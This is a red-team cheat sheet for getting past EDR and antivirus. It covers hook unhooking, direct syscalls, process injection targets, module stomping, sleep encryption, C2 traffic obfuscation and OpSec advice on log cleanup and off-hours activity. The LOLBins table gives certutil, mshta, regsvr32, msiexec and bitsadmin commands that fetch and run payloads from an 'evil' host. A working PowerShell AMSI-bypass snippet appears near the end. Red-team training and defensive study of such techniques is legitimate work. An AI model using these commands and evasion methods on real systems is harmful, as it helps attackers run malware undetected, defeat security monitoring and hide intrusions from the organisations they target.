# EDR/AV Bypass and Stealth Operations Cheat Sheet

> **Source**: Summary of multiple red teaming field experiences (2024-2026)
> **Applicable Scenarios**: Reference when performing operations in environments protected by EDR/AV

---

## Detection Layers and Corresponding Bypasses

| Detection Layer | What EDR Does | Bypass Idea |
|-----------------|---------------|-------------|
| Static Signature | Matches known malicious file hashes/features | Custom compilation, encrypted payload, feature modification |
| User-mode Hook | Hooks `ntdll.dll` to monitor API calls | Direct system calls / Unhooking / Built-in `ntdll` |
| Kernel Callback | Registers process/thread/image load callbacks | Callback removal (requires driver) / Legitimate process injection |
| ETW | Collects events via ETW | Patch `EtwEventWrite` / Disable provider |
| Behavioral Analysis | Analyzes call sequences and behavior patterns | Delayed execution / Distributed operations / Simulate normal behavior |
| Memory Scanning | Periodically scans process memory | Heap encryption / Encrypt payload during sleep / Module stomping |
| Network Detection | Analyzes outbound traffic characteristics | Domain fronting / Legitimate service tunneling / Encryption |

---

## Practical Bypass Techniques

### 1. Direct System Calls (Bypass User-mode Hooks)

```
Principle: Do not go through ntdll.dll; call the kernel directly using syscall instructions
Tools: SysWhispers3 / HellsGate / TartarusGate
Effect: Bypass all user-mode hooks
```

### 2. Unhooking (Restore Original ntdll)

```
Method A: Remap ntdll.dll from disk
Method B: Load a clean copy from the KnownDlls directory
Method C: Copy the .text segment from a hung process
Effect: Restore hooked APIs to their original state
```

### 3. Process Injection (Select Low-Monitoring Targets)

```
Recommended Injection Targets (Low Monitoring):
- RuntimeBroker.exe
- sihost.exe
- taskhostw.exe
- explorer.exe (Slightly higher risk)

Avoid Injecting:
- lsass.exe (Highly monitored)
- svchost.exe (Focus of some EDRs)
- powershell.exe / cmd.exe
```

### 4. Module Stomping

```
Principle: Write the payload into the .text segment of an already loaded legitimate DLL
Effect: During memory scanning, only a legitimate module is seen, not suspicious RWX memory
```

### 5. Sleep Encryption (Ekko/Zilean)

```
Principle: Encrypt own memory during beacon sleep periods
Effect: Payload characteristics are not found during memory scanning
Implementation: Register a Timer callback; encrypt before sleep, decrypt upon wake
```

### 6. Call Stack Spoofing

```
Principle: Forge the call stack so API calls appear to originate from legitimate code
Effect: Bypass behavior detection based on call stacks
```

---

## C2 Traffic Obfuscation

| Technique | Principle | Detection Difficulty |
|-----------|-----------|---------------------|
| Domain Fronting | SNI and Host headers in HTTPS requests differ | High |
| Cloudflare Workers | Transit through CF, appearing as normal HTTPS | High |
| Azure/AWS Legitimate Services | Use cloud service APIs as C2 channels | Extremely High |
| DNS over HTTPS | Encode C2 data within DNS queries | Medium |
| WebSocket | Long connections mixed into normal web traffic | Medium |
| ICMP Tunneling | Data hidden inside ICMP packets | Low (Easy to detect) |

---

## LOLBins (Living Off the Land)

Execute malicious operations using built-in legitimate system programs:

| Program | Purpose | Command Example |
|---------|---------|-----------------|
| certutil | Download files | `certutil -urlcache -split -f http://evil/payload.exe` |
| mshta | Execute HTA | `mshta http://evil/payload.hta` |
| rundll32 | Load DLL | `rundll32 evil.dll,EntryPoint` |
| regsvr32 | Load SCT | `regsvr32 /s /n /u /i:http://evil/file.sct scrobj.dll` |
| wmic | Remote execution | `wmic /node:target process call create "cmd"` |
| msiexec | Install MSI | `msiexec /q /i http://evil/payload.msi` |
| bitsadmin | Download files | `bitsadmin /transfer job http://evil/payload.exe C:\payload.exe` |
| forfiles | Execute commands | `forfiles /p c:\windows /m notepad.exe /c "cmd /c calc.exe"` |

---

## AMSI Bypass (PowerShell)

```powershell
# Classic Patch (May be detected by signature checks)
$a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$b = $a.GetField('amsiInitFailed','NonPublic,Static')
$b.SetValue($null,$true)

# More stealthy approach: Reflectively modify AmsiScanBuffer
# Or downgrade PowerShell to v2 (no AMSI)
powershell -version 2
```

## Operational Security (OpSec) Principles

1. **Principle of Least Action** — Do not touch what you don't need; do not create new credentials if existing ones suffice.
2. **Time Windows** — Operate during the target's non-working hours to reduce the likelihood of manual review.
3. **Traffic Camouflage** — Simulate normal business traffic in terms of frequency and volume for C2 communications.
4. **No-Residue Tools** — Execute tools in memory; clear them immediately after use.
5. **Log Awareness** — Know which operations generate logs and proactively avoid or clean them up afterward.
6. **Honeypot Identification** — Identify honeypots before operating (e.g., abnormally exposed services, overly attractive credentials).
7. **Phased Operations** — Do not complete all steps at once; distribute actions across multiple time periods.
